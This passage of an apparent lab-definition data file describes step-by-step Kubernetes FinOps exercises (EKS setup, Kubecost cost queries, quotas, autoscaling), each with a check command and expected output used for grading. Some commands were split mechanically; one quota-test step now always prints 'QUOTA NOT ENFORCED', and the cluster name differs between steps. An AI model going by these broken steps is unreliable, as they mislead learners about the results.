        checkCommand: 'kubectl get pvc mysql-pvc',
        expectedOutput: '20Gi'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '139',
    environment: 'kubernetes',
    description: 'You just joined SkillCloud Ltd. as a FinOps Engineer. Your first assignment: give the company real-time visibility into Kubernetes spending. You will provision an EKS cluster, install Kubecost, query live cost allocation APIs, surface rightsizing recommendations, identify abandoned workloads, configure budget alerts, and export weekly cost reports as CI artefacts.',
    objective: 'Complete 10 sequential missions that mirror a real FinOps Engineer onboarding: cluster setup → Kubecost installation → cost allocation queries → savings recommendations → budget alerting → automated reporting.',
    steps: [
      {
        id: 'step-1',
        title: 'Mission 1 — Verify Your FinOps Toolkit',
        instruction: 'Before deploying any infrastructure, verify that all required CLI tools are installed and functional. A FinOps Engineer\'s workstation needs AWS CLI, kubectl, eksctl, and Helm.',
        summary: 'Confirm all required tools are installed.',
        whyNeeded: 'Running cluster commands with mismatched CLI versions causes subtle failures that are difficult to debug. Version-pinning and pre-flight checks are standard practice in production FinOps pipelines.',
        pillarConnection: 'Operational Excellence — environment verification before deployment prevents wasted provisioning time caused by tool version mismatches.',
        commands: [
          {
            text: 'aws --version',
            explanation: 'Verifies the AWS CLI is installed. Expected output: aws-cli/2.x.x Python/3.x — if not found, install via "curl https://awscli.amazonaws.com/AWSCLIV2.pkg -o AWSCLIV2.pkg && sudo installer -pkg AWSCLIV2.pkg -target /"'
          },
          {
            text: 'kubectl version --client --output=yaml | grep gitVersion',
            explanation: 'Verifies kubectl is installed. Expected output: gitVersion: v1.32.x — if not found, install via "brew install kubectl"'
          },
          {
            text: 'eksctl version',
            explanation: 'Verifies eksctl is installed. Expected output: 0.192.0 — if not found, install via "brew tap weaveworks/tap && brew install weaveworks/tap/eksctl"'
          },
          {
            text: 'helm version --short',
            explanation: 'Verifies Helm is installed. Expected output: v3.17.x — if not found, install via "brew install helm"'
          }
        ],
        checkCommand: 'helm version --short | grep -o "v3"',
        expectedOutput: 'v3'
      },
      {
        id: 'step-2',
        title: 'Mission 2 — Provision the EKS Cluster',
        instruction: 'Create a managed EKS cluster named "skill-finops" with 3 worker nodes in us-east-1. This is the cluster you will monitor with Kubecost throughout this lab.',
        summary: 'Provision a 3-node managed EKS cluster.',
        whyNeeded: 'Kubecost needs a real Kubernetes cluster with running workloads to generate meaningful cost data. A managed node group simplifies the setup — eksctl handles the CloudFormation, IAM roles, VPC, and node bootstrapping automatically.',
        pillarConnection: 'Cost Optimization — understanding the cost of the cluster itself (node instances, EBS volumes, NAT gateway, load balancers) is the first step in FinOps. You can only optimise what you can see.',
        commands: [
          {
            text: 'eksctl create cluster \\\n  --name skill-finops \\\n  --version 1.31 \\\n  --region us-east-1 \\\n  --nodes 3 \\\n  --node-type t3.medium \\\n  --managed',
            explanation: 'Provisions a managed EKS cluster. The --managed flag uses AWS-managed node groups, which handle node patching and are required for some Kubecost features. t3.medium provides 2 vCPU / 4 GiB — adequate for this lab without unnecessary cost.'
          },
          {
            text: 'aws eks update-kubeconfig --name skill-finops --region us-east-1',
            explanation: 'Updates your local kubeconfig to point kubectl at the new cluster. After this command, all kubectl commands target skill-finops.'
          }
        ],
        checkCommand: 'kubectl get nodes --no-headers | awk \'{print $2}\' | sort -u',
        expectedOutput: 'Ready'
      },
      {
        id: 'step-3',
        title: 'Mission 3 — Install Kubecost with Prometheus Integration',
        instruction: 'Deploy Kubecost using its official Helm chart, enabling the bundled Prometheus for metrics collection and setting a 15-day retention window.',
        summary: 'Deploy Kubecost with metrics backend.',
        whyNeeded: 'Kubecost needs Prometheus to collect CPU, memory, and network utilisation data from every pod. Without Prometheus, cost allocation falls back to request-based estimates only, which are less accurate.',
        pillarConnection: 'Cost Optimization — the Inform phase of the FinOps lifecycle requires accurate, granular data. Prometheus-backed Kubecost provides pod-level precision rather than node-level approximations.',
        commands: [
        { text: 'helm repo add kubecost https://kubecost.github.io/cost-analyzer/', explanation: 'Registers the official Kubecost Helm repository and refreshes the local chart index. (Part 1)' },
        { text: 'helm repo update', explanation: 'Registers the official Kubecost Helm repository and refreshes the local chart index. (Part 2)' },
        {
                    text: 'helm install kubecost kubecost/cost-analyzer \\\n  --namespace kubecost --create-namespace \\\n  --set prometheus.server.retention=15d \\\n  --set prometheus.server.persistentVolume.size=10Gi \\\n  --set kubecostProductConfigs.clusterName=lab-cluster',
                    explanation: 'Installs Kubecost with its bundled Prometheus, 15-day metric retention, 10 GiB persistent storage for historical data, and a human-readable cluster name that appears in all reports.'
                  }
        ],
        checkCommand: 'kubectl get pods -n kubecost -l app=cost-analyzer -o jsonpath="{.items[0].status.phase}"',
        expectedOutput: 'Running'
      },
      {
        id: 'step-4',
        title: 'Mission 4 — Wait for Startup and Open the Cost API',
        instruction: 'Wait for the cost-analyzer pod to become Ready, then open a port-forward to the Kubecost HTTP API so subsequent steps can query it locally.',
        summary: 'Confirm Kubecost is live and reachable.',
        whyNeeded: 'Kubecost bootstraps Prometheus and loads cloud pricing data on first start. Querying the API before initialisation completes returns empty results — waiting for the Ready condition avoids misleading output.',
        pillarConnection: 'Operational Excellence — verifying service readiness before querying is a production-grade discipline that prevents false negatives during automated FinOps pipelines.',
        commands: [
        {
                    text: 'kubectl wait --for=condition=Ready pod -l app=cost-analyzer -n kubecost --timeout=180s',
                    explanation: 'Blocks until the cost-analyzer pod\'s Ready condition is True. The 180-second timeout accommodates cloud clusters where image pulls take longer than in local environments.'
                  },
        {
                    text: 'kubectl port-forward deployment/kubecost-cost-analyzer 9090 -n kubecost &',
                    explanation: 'Opens a background port-forward so the Kubecost HTTP API is reachable at localhost:9090 from your terminal. The & runs it in the background so your shell stays interactive.'
                  },
        { text: 'sleep 3', explanation: 'Waits 3 seconds for the port-forward to establish, then calls the Kubecost health endpoint. A response of "OK" confirms the API is ready to serve cost queries. (Part 1)' },
        { text: 'curl -s http://localhost:9090/healthz', explanation: 'Waits 3 seconds for the port-forward to establish, then calls the Kubecost health endpoint. A response of "OK" confirms the API is ready to serve cost queries. (Part 2)' }
        ],
        checkCommand: 'curl -s http://localhost:9090/healthz',
        expectedOutput: 'OK'
      },
      {
        id: 'step-5',
        title: 'Mission 5 — Query Namespace Cost Allocation',
        instruction: 'Call the Kubecost /model/allocation API to retrieve a 7-day cost breakdown grouped by Kubernetes namespace, then parse the JSON to print a ranked cost table.',
        summary: 'Pull live per-namespace spend data.',
        whyNeeded: 'Namespace-level cost allocation is the foundation of FinOps chargeback. It answers "which team spent what?" — the first question every engineering manager and finance partner asks.',
        pillarConnection: 'Cost Optimization — the Inform phase starts here: without namespace attribution, cost ownership is impossible and optimisation is guesswork.',
        commands: [
        { text: 'curl -s "http://localhost:9090/model/allocation?window=7d&aggregate=namespace&accumulate=true" -o allocation.json', explanation: 'Queries 7-day namespace costs then parses allocation.json to print the top-10 namespaces ranked by total spend with CPU and RAM cost breakdowns. (Part 1)' },
        { text: 'python3 << \'PYEOF\'\nimport json\nd = json.load(open(\'allocation.json\'))\ndata = d[\'data\'][0] if d.get(\'data\') else {}\nranked = sorted(data.items(), key=lambda x: x[1][\'totalCost\'], reverse=True)\nprint(f"{\'Namespace\':<30} {\'Total Cost ($)\':<15} {\'CPU ($)\':<12} {\'RAM ($)\':<12}")\nprint(\'-\' * 70)\nfor ns, v in ranked[:10]:\n    tc = v[\'totalCost\']; cc = v[\'cpuCost\']; rc = v[\'ramCost\']\n    print(f\'{ns:<30} {tc:<15.4f} {cc:<12.4f} {rc:<12.4f}\')\nPYEOF', explanation: 'Queries 7-day namespace costs then parses allocation.json to print the top-10 namespaces ranked by total spend with CPU and RAM cost breakdowns. (Part 2)' }
        ],
        checkCommand: 'ls allocation.json',
        expectedOutput: 'allocation.json'
      },
      {
        id: 'step-6',
        title: 'Mission 6 — Label-Based Team Cost Attribution',
        instruction: 'Re-query the allocation API aggregated by the "team" label to produce a per-team cost breakdown suitable for internal showback or chargeback.',
        summary: 'Attribute spend to engineering teams via labels.',
        whyNeeded: 'Namespace grouping works for simple orgs, but teams often share namespaces or own resources across multiple namespaces. Label-based attribution using a "team" label produces the clean, team-level view that finance partners need for chargeback.',
        pillarConnection: 'Cost Optimization — label-based showback is the Allocate phase of the FinOps lifecycle. It creates the accountability loop that changes engineering behaviour around resource consumption.',
        commands: [
          {
            text: 'curl -s "http://localhost:9090/model/allocation?window=7d&aggregate=label:team&accumulate=true" -o team-costs.json',
            explanation: 'Aggregates the same 7-day window by the Kubernetes label key "team". Pods without this label appear under the "__unallocated__" bucket — useful for identifying untagged workloads.'
          },
          {
            text: 'python3 -c "\nimport json\nd = json.load(open(\'team-costs.json\'))\ndata = d[\'data\'][0] if d.get(\'data\') else {}\nfor team, v in sorted(data.items(), key=lambda x: x[1][\'totalCost\'], reverse=True):\n    print(f\'{team}: \\${v[\"totalCost\"]:.4f}\')\n"',
            explanation: 'Prints a ranked team cost list. The __unallocated__ entry reveals spend from pods missing the team label — a direct signal that the tagging policy needs enforcement.'
          }
        ],
        checkCommand: 'ls team-costs.json',
        expectedOutput: 'team-costs.json'
      },
      {
        id: 'step-7',
        title: 'Mission 7 — CPU and Memory Rightsizing Recommendations',
        instruction: 'Query the Kubecost request-sizing savings API to get data-driven recommendations for reducing over-provisioned pod resource requests.',
        summary: 'Surface rightsizing opportunities across all deployments.',
        whyNeeded: 'The average Kubernetes cluster over-provisions CPU by 5× and memory by 2×. Rightsizing requests reduces node count requirements and directly cuts cloud spend — typically the single largest optimisation lever available.',
        pillarConnection: 'Cost Optimization — rightsizing is the core Optimise phase action. It reduces waste without changing application behaviour, making it the safest and highest-ROI FinOps lever.',
        commands: [
          {
            text: 'curl -s "http://localhost:9090/model/savings/requestSizingV2?window=7d&targetCPUUtilization=0.65&targetRAMUtilization=0.65" -o rightsizing.json',
            explanation: 'Requests rightsizing recommendations targeting 65% CPU and RAM utilisation. The window=7d parameter uses a week of real usage data for statistically stable recommendations rather than volatile short-term spikes.'
          },
          {
            text: 'python3 -c "\nimport json\nd = json.load(open(\'rightsizing.json\'))\nrecs = d.get(\'recommendations\', [])\ntotal_savings = sum(r.get(\'monthlySavings\', 0) for r in recs)\nprint(f\'Total monthly savings potential: \\${total_savings:.2f}\')\nprint(f\'Containers with recommendations: {len(recs)}\')\nfor r in sorted(recs, key=lambda x: x.get(\'monthlySavings\', 0), reverse=True)[:5]:\n    print(f\'  {r.get(\"containerName\",\"\")}: save \\${r.get(\"monthlySavings\",0):.2f}/month\')\n"',
            explanation: 'Parses the recommendations and prints total monthly savings potential plus the top-5 containers by savings amount.'
          }
        ],
        checkCommand: 'ls rightsizing.json',
        expectedOutput: 'rightsizing.json'
      },
      {
        id: 'step-8',
        title: 'Mission 8 — Identify Abandoned and Idle Workloads',
        instruction: 'Query the Kubecost abandoned workloads API to find deployments with zero traffic and nearly zero CPU usage that are burning money without delivering value.',
        summary: 'Find workloads you can safely delete or scale to zero.',
        whyNeeded: 'Abandoned workloads — forgotten staging deployments, test services left running, old feature branches — often account for 15–30% of a cluster\'s monthly bill. Deleting them has zero business impact but immediate cost impact.',
        pillarConnection: 'Cost Optimization — removing abandoned workloads is the fastest, lowest-risk cost reduction action available. It requires no code changes and no performance trade-offs.',
        commands: [
          {
            text: 'curl -s "http://localhost:9090/model/savings/abandonedWorkloads?window=7d" -o abandoned.json',
            explanation: 'Returns deployments that had near-zero CPU utilisation and received no inbound traffic over the past 7 days, along with their estimated monthly cost.'
          },
          {
            text: 'python3 -c "\nimport json\nd = json.load(open(\'abandoned.json\'))\nworkloads = d.get(\'recommendations\', [])\ntotal = sum(w.get(\'monthlySavings\', 0) for w in workloads)\nprint(f\'Abandoned workloads found: {len(workloads)}\')\nprint(f\'Monthly waste: \\${total:.2f}\')\nfor w in workloads[:5]:\n    ns = w.get(\"namespace\", \"\")\n    name = w.get(\"controllerName\", \"\")\n    cost = w.get(\"monthlySavings\", 0)\n    print(f\'  {ns}/{name}: \\${cost:.2f}/month\')\n"',
            explanation: 'Parses the response and lists the top-5 most expensive abandoned workloads with their namespace, name, and monthly waste amount.'
          }
        ],
        checkCommand: 'ls abandoned.json',
        expectedOutput: 'abandoned.json'
      },
      {
        id: 'step-9',
        title: 'Mission 9 — Configure Namespace Budget Alerts',
        instruction: 'Create a Kubecost alert ConfigMap that fires a Slack webhook when the production namespace exceeds $50/day, and the staging namespace exceeds $20/day.',
        summary: 'Wire real-time budget alerts to engineering channels.',
        whyNeeded: 'Cost dashboards require someone to check them. Push alerts ensure the right person is notified within minutes of a budget breach — not at month-end when the bill has already been issued.',
        pillarConnection: 'Cost Optimization — budget alerting is the Operate phase of FinOps. It transforms cost visibility from a monthly reporting exercise into a continuous operational discipline.',
        commands: [
          {
            text: 'cat > kubecost-alerts.yaml << \'EOF\'\napiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: kubecost-alerts\n  namespace: kubecost\ndata:\n  alerts.json: |\n    [\n      {\n        "type": "budget",\n        "threshold": 50,\n        "window": "1d",\n        "aggregation": "namespace",\n        "filter": "namespace:production",\n        "slackWebhookUrl": "https://hooks.slack.com/services/REPLACE/WITH/REAL"\n      },\n      {\n        "type": "budget",\n        "threshold": 20,\n        "window": "1d",\n        "aggregation": "namespace",\n        "filter": "namespace:staging",\n        "slackWebhookUrl": "https://hooks.slack.com/services/REPLACE/WITH/REAL"\n      }\n    ]\nEOF',
            explanation: 'Defines two budget alerts in the Kubecost alerts.json schema: production capped at $50/day and staging at $20/day, each routing to a Slack webhook.'
          },
          {
            text: 'kubectl apply -f kubecost-alerts.yaml',
            explanation: 'Applies the ConfigMap. Kubecost\'s alert manager watches this ConfigMap and loads the new rules within one scrape interval (default 60s).'
          }
        ],
        checkCommand: 'kubectl get configmap kubecost-alerts -n kubecost -o jsonpath="{.metadata.name}"',
        expectedOutput: 'kubecost-alerts'
      },
      {
        id: 'step-10',
        title: 'Mission 10 — Export Weekly Cost Report as CI Artefact',
        instruction: 'Write a shell script that pulls namespace allocation data from Kubecost, formats it as a dated CSV, and saves it as a pipeline artefact for audit records.',
        summary: 'Automate weekly cost report generation.',
        whyNeeded: 'Cost data in Kubecost is ephemeral — it only retains the configured window. Exporting to CSV on a schedule creates a permanent, version-controlled cost history that survives cluster resets and Kubecost reinstalls.',
        pillarConnection: 'Operational Excellence — automated artefact generation is the FinOps maturity step that transitions teams from manual reporting to continuous, auditable cost governance.',
        commands: [
          {
            text: 'cat > generate-cost-report.sh << \'EOF\'\n#!/bin/bash\nDATE=$(date +%Y-%m-%d)\nOUTPUT="cost-report-${DATE}.csv"\ncurl -s "http://localhost:9090/model/allocation?window=7d&aggregate=namespace&accumulate=true" \\\n  | python3 -c "\nimport sys, json, csv\nd = json.load(sys.stdin)\ndata = d.get(\'data\', [{}])[0]\nwriter = csv.writer(sys.stdout)\nwriter.writerow([\'namespace\', \'totalCost\', \'cpuCost\', \'ramCost\', \'networkCost\', \'pvCost\'])\nfor ns, v in sorted(data.items(), key=lambda x: x[1][\'totalCost\'], reverse=True):\n    writer.writerow([ns, round(v[\'totalCost\'],4), round(v[\'cpuCost\'],4), round(v[\'ramCost\'],4), round(v.get(\'networkCost\',0),4), round(v.get(\'pvCost\',0),4)])\n" > "$OUTPUT"\necho "Report written: $OUTPUT"\nEOF\nchmod +x generate-cost-report.sh',
            explanation: 'Creates an executable shell script that queries Kubecost, parses the JSON with Python, and writes a CSV with namespace, total cost, and per-resource-type cost columns.'
          },
          {
            text: './generate-cost-report.sh',
            explanation: 'Runs the script and generates a dated CSV file (e.g., cost-report-2025-06-15.csv) in the current directory, ready to be uploaded as a CI artefact or committed to a cost-tracking repository.'
          }
        ],
        checkCommand: 'ls cost-report-*.csv',
        expectedOutput: 'cost-report-'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '140',
    environment: 'kubernetes',
    description: 'Build a FinOps-grade resource governance layer on Kubernetes using ResourceQuotas, LimitRanges, PriorityClasses, HPA, and VPA — with real enforcement verification and automated quota utilisation reporting.',
    objective: 'Apply the Kubernetes resource management primitives that prevent runaway spend, enforce team cost accountability, and enable the scheduler to make cost-aware preemption decisions.',
    steps: [
      {
        id: 'step-1',
        title: 'Audit Current Namespace Resource Usage',
        instruction: 'Create the dev namespace and immediately audit its current resource consumption and quota state before adding any governance controls.',
        summary: 'Establish a baseline before adding governance.',
        whyNeeded: 'Applying quotas without knowing current usage is dangerous — you can accidentally quota below what is already running and trigger pod evictions. Auditing first ensures quotas are additive, not disruptive.',
        pillarConnection: 'Cost Optimization — the FinOps Inform phase applies to governance too: measure first, constrain second. Blind quota enforcement has caused production outages at major cloud operators.',
        commands: [
          {
            text: 'kubectl create namespace dev --dry-run=client -o yaml | kubectl apply -f -',
            explanation: 'Creates the dev namespace idempotently. --dry-run=client generates the manifest locally, then kubectl apply creates it only if it does not already exist.'
          },
          {
            text: 'kubectl get pods -n dev -o custom-columns="NAME:.metadata.name,CPU_REQ:.spec.containers[*].resources.requests.cpu,MEM_REQ:.spec.containers[*].resources.requests.memory" 2>/dev/null || echo "No pods in dev namespace yet"',
            explanation: 'Lists all pods with their declared resource requests. Pods with <none> in any column are unguarded — they will consume unbounded resources until a LimitRange is applied.'
          },
          {
            text: 'kubectl describe resourcequota -n dev 2>/dev/null || echo "No quotas applied yet — namespace is unconstrained"',
            explanation: 'Checks for existing ResourceQuotas. In a freshly created namespace this returns nothing, confirming there are no spending controls in place before this lab.'
          }
        ],
        checkCommand: 'kubectl get namespace dev -o jsonpath="{.status.phase}"',
        expectedOutput: 'Active'
      },
      {
        id: 'step-2',
        title: 'Apply a ResourceQuota to Cap Team Spend',
        instruction: 'Create a ResourceQuota that hard-limits the dev namespace to 4 CPU cores, 8 GiB of RAM, and 20 pods — preventing any single team from consuming more than their allocated share of the cluster.',
        summary: 'Enforce hard resource ceilings per namespace.',
        whyNeeded: 'Without a ResourceQuota, one misconfigured deployment can monopolise an entire node and starve other teams. ResourceQuotas are the primary mechanism for cost chargeback enforcement in multi-tenant clusters.',
        pillarConnection: 'Cost Optimization — ResourceQuotas are the Kubernetes implementation of FinOps cost guardrails. They make overspend a configuration error rather than an operational surprise.',
        commands: [
          {
            text: 'cat > dev-quota.yaml << \'EOF\'\napiVersion: v1\nkind: ResourceQuota\nmetadata:\n  name: dev-quota\n  namespace: dev\nspec:\n  hard:\n    requests.cpu: "4"\n    requests.memory: "8Gi"\n    limits.cpu: "8"\n    limits.memory: "16Gi"\n    count/pods: "20"\n    count/services: "10"\n    count/persistentvolumeclaims: "5"\nEOF',
            explanation: 'Defines hard limits on CPU/memory requests and limits separately, plus object-count limits. Requests govern scheduling; limits govern runtime. Separating them catches both over-scheduling and node-OOM risks.'
          },
          {
            text: 'kubectl apply -f dev-quota.yaml',
            explanation: 'Applies the ResourceQuota. From this point, any kubectl apply that would exceed these limits will be rejected by the API server with an "exceeded quota" error.'
          },
          {
            text: 'kubectl describe resourcequota dev-quota -n dev',
            explanation: 'Prints the quota with both the hard limits and current usage side-by-side, confirming the quota is active and showing remaining capacity.'
          }
        ],
        checkCommand: 'kubectl get resourcequota dev-quota -n dev -o jsonpath="{.spec.hard.requests\\.cpu}"',
        expectedOutput: '4'
      },
      {
        id: 'step-3',
        title: 'Apply a LimitRange for Container Defaults',
        instruction: 'Create a LimitRange that injects default CPU and memory requests/limits into every container that does not specify its own — eliminating the "unguarded pod" class of cost risk.',
        summary: 'Inject safe resource defaults into every container.',
        whyNeeded: 'Developers frequently deploy pods without resource requests. Without a LimitRange, those pods run with unlimited CPU and RAM. With a LimitRange, they automatically receive safe defaults even if the developer forgets to set them.',
        pillarConnection: 'Cost Optimization — LimitRanges are a defence-in-depth control that catches the human error of missing resource declarations. They prevent accidental cost spikes from development shortcuts taken under deadline pressure.',
        commands: [
          {
            text: 'cat > dev-limitrange.yaml << \'EOF\'\napiVersion: v1\nkind: LimitRange\nmetadata:\n  name: dev-defaults\n  namespace: dev\nspec:\n  limits:\n  - type: Container\n    default:\n      cpu: "500m"\n      memory: "512Mi"\n    defaultRequest:\n      cpu: "100m"\n      memory: "128Mi"\n    max:\n      cpu: "2"\n      memory: "4Gi"\n    min:\n      cpu: "50m"\n      memory: "64Mi"\nEOF',
            explanation: 'Defines defaults (500m CPU, 512Mi RAM limit; 100m CPU, 128Mi RAM request) and hard per-container maximums (2 CPU, 4Gi RAM). Any container requesting more than max is rejected; any without requests gets defaultRequest injected automatically.'
          },
          {
            text: 'kubectl apply -f dev-limitrange.yaml',
            explanation: 'Applies the LimitRange. It takes effect immediately for all new pods — existing pods are not affected until they are recreated.'
          },
          {
            text: 'kubectl describe limitrange dev-defaults -n dev',
            explanation: 'Confirms the LimitRange is active and shows the effective default, min, and max values that will be applied to containers in this namespace.'
          }
        ],
        checkCommand: 'kubectl get limitrange dev-defaults -n dev -o jsonpath="{.spec.limits[0].default.cpu}"',
        expectedOutput: '500m'
      },
      {
        id: 'step-4',
        title: 'Verify Quota Enforcement in Practice',
        instruction: 'Attempt to schedule a pod that exceeds the quota and confirm that the API server rejects it, proving the governance layer works before you rely on it in production.',
        summary: 'Confirm that over-quota workloads are rejected.',
        whyNeeded: 'FinOps controls that are not tested are not controls — they are aspirations. Verifying rejection under a known-bad deployment proves the quota is actively enforced and not silently bypassed.',
        pillarConnection: 'Operational Excellence — testing governance controls in a controlled environment mirrors the security practice of penetration testing: find the gap before your adversary (or your on-call engineer) does.',
        commands: [
        { text: 'kubectl run quota-test --image=nginx:alpine --namespace=dev --requests="cpu=10" 2>&1 | tee /tmp/quota-test.log', explanation: 'Attempts to create a pod requesting 10 CPU cores, which far exceeds the 4-core quota. The command is expected to fail; tee captures the output and the || clause prints the expected result. (Part 1)' },
        { text: 'echo "QUOTA NOT ENFORCED" || echo "QUOTA ENFORCED — pod was rejected as expected"', explanation: 'Attempts to create a pod requesting 10 CPU cores, which far exceeds the 4-core quota. The command is expected to fail; tee captures the output and the || clause prints the expected result. (Part 2)' },
        {
                    text: 'cat /tmp/quota-test.log',
                    explanation: 'Displays the full API server rejection message, which contains "exceeded quota: dev-quota" confirming precisely which quota rule blocked the deployment.'
                  }
        ],
        checkCommand: 'kubectl describe resourcequota dev-quota -n dev | grep "requests.cpu"',
        expectedOutput: 'requests.cpu'
      },
      {
        id: 'step-5',
        title: 'Create PriorityClasses for Cost-Aware Preemption',
        instruction: 'Define two PriorityClasses — one for production-critical workloads and one for development workloads — so the Kubernetes scheduler can make cost-aware eviction decisions under resource pressure.',
        summary: 'Enable the scheduler to evict cheap work before expensive work.',
        whyNeeded: 'Without PriorityClasses, the scheduler evicts pods in arbitrary order during a node-pressure event. With them, dev workloads (cheapest to lose) are evicted first, protecting production workloads that generate revenue.',
        pillarConnection: 'Cost Optimization — PriorityClasses implement the FinOps principle of workload tiering. They ensure that money spent on production reliability is not wasted evicting the wrong pods during incidents.',
        commands: [
          {
            text: 'cat > priority-classes.yaml << \'EOF\'\napiVersion: scheduling.k8s.io/v1\nkind: PriorityClass\nmetadata:\n  name: prod-critical\nvalue: 1000000\nglobalDefault: false\npreemptionPolicy: PreemptLowerPriority\ndescription: "Production critical — never evict. Assign only to revenue-generating services."\n---\napiVersion: scheduling.k8s.io/v1\nkind: PriorityClass\nmetadata:\n  name: dev-low\nvalue: 100\nglobalDefault: false\npreemptionPolicy: PreemptLowerPriority\ndescription: "Development workloads — first to be evicted under node pressure."\nEOF',
            explanation: 'Creates a 10,000:1 priority ratio between production and development workloads. During a node-pressure eviction event, all dev-low pods will be evicted before a single prod-critical pod is touched.'
          },
          {
            text: 'kubectl apply -f priority-classes.yaml',
            explanation: 'Registers both PriorityClasses cluster-wide. They are not namespaced — any namespace can reference them by name in a pod spec via priorityClassName.'
          },
          {
            text: 'kubectl get priorityclass prod-critical dev-low',
            explanation: 'Lists both classes with their priority values, confirming they are registered and showing the preemption policy.'
          }
        ],
        checkCommand: 'kubectl get priorityclass prod-critical -o jsonpath="{.value}"',
        expectedOutput: '1000000'
      },
      {
        id: 'step-6',
        title: 'Deploy a Workload with HPA Within Quota Bounds',
        instruction: 'Deploy an nginx workload with explicit resource requests and configure a HorizontalPodAutoscaler with a maximum replica count deliberately capped below the pod quota — ensuring autoscaling cannot exhaust the namespace budget.',
        summary: 'Wire HPA so it cannot exceed your quota.',
        whyNeeded: 'HPA without a quota ceiling is a cost liability: a traffic spike can trigger unbounded horizontal scaling. Setting maxReplicas below the pod quota creates a natural cost ceiling that prevents autoscaling from consuming the entire namespace allocation.',
        pillarConnection: 'Cost Optimization — bounding HPA within quota constraints is the Operate phase of FinOps for autoscaling: you get elasticity without unlimited spend exposure.',
        commands: [
          {
            text: 'kubectl create deployment web-app --image=nginx:alpine --replicas=1 --namespace=dev',
            explanation: 'Creates a single-replica nginx deployment in the dev namespace. Without resource requests, the LimitRange from step-3 injects defaults automatically.'
          },
          {
            text: 'kubectl set resources deployment web-app \\\n  --requests=cpu=100m,memory=128Mi \\\n  --limits=cpu=500m,memory=512Mi \\\n  -n dev',
            explanation: 'Patches the deployment with explicit resource declarations that satisfy both the LimitRange (above minimum, below maximum) and leave headroom within the ResourceQuota for other workloads.'
          },
          {
            text: 'kubectl autoscale deployment web-app \\\n  --cpu-percent=60 \\\n  --min=1 \\\n  --max=5 \\\n  -n dev',
            explanation: 'Creates an HPA that scales between 1 and 5 replicas at 60% CPU utilisation. With 100m CPU request per pod, 5 replicas consume 500m total — well within the 4-core quota ceiling.'
          }
        ],
        checkCommand: 'kubectl get hpa web-app -n dev -o jsonpath="{.spec.maxReplicas}"',
        expectedOutput: '5'
      },
      {
        id: 'step-7',
        title: 'Apply VPA in Recommendation-Only Mode',
        instruction: 'Create a VerticalPodAutoscaler for the web-app deployment in Off mode, which generates rightsizing recommendations without modifying running pods — giving you data before taking any action.',
        summary: 'Get VPA recommendations without disrupting workloads.',
        whyNeeded: 'VPA in Auto mode restarts pods to apply recommendations, which can cause disruption without review. Off mode (recommendation-only) is the safe starting point: it collects usage data and surfaces recommendations, but waits for a human or GitOps pipeline to apply them.',
        pillarConnection: 'Cost Optimization — VPA recommendation mode is the FinOps practice of continuous rightsizing. It feeds an improvement loop: deploy → measure → recommend → review → patch → repeat.',
        commands: [
          {
            text: 'cat > web-app-vpa.yaml << \'EOF\'\napiVersion: autoscaling.k8s.io/v1\nkind: VerticalPodAutoscaler\nmetadata:\n  name: web-app-vpa\n  namespace: dev\nspec:\n  targetRef:\n    apiVersion: apps/v1\n    kind: Deployment\n    name: web-app\n  updatePolicy:\n    updateMode: "Off"\n  resourcePolicy:\n    containerPolicies:\n    - containerName: nginx\n      minAllowed:\n        cpu: 50m\n        memory: 64Mi\n      maxAllowed:\n        cpu: "1"\n        memory: "1Gi"\nEOF',
            explanation: 'Defines a VPA in Off mode targeting web-app. The resourcePolicy bounds prevent the VPA from recommending values outside sensible ranges — it cannot recommend below 50m CPU or above 1 full core.'
          },
          {
            text: 'kubectl apply -f web-app-vpa.yaml',
            explanation: 'Creates the VPA object. Kubernetes will begin collecting metrics and building a histogram of resource usage. Recommendations appear in the VPA status after a few minutes of data collection.'
          },
          {
            text: 'kubectl describe vpa web-app-vpa -n dev',
            explanation: 'Shows the VPA object including any recommendations generated so far. The recommendation section grows more accurate as more usage data accumulates over time.'
          }
        ],
        checkCommand: 'kubectl get vpa web-app-vpa -n dev -o jsonpath="{.spec.updatePolicy.updateMode}"',
        expectedOutput: 'Off'
      },
      {
        id: 'step-8',
        title: 'Generate a Quota Utilisation Report',
        instruction: 'Write a Python script that queries the dev namespace quota via kubectl, calculates utilisation per resource, and saves a machine-readable JSON report for ingestion by any FinOps dashboard or CI pipeline.',
        summary: 'Automate quota utilisation reporting.',
        whyNeeded: 'ResourceQuotas enforce ceilings, but without utilisation reporting you cannot tell whether the ceiling is set correctly. A team at 95% utilisation needs a quota review; a team at 5% is over-allocated and wasting money. Automated reports make this visible at scale.',
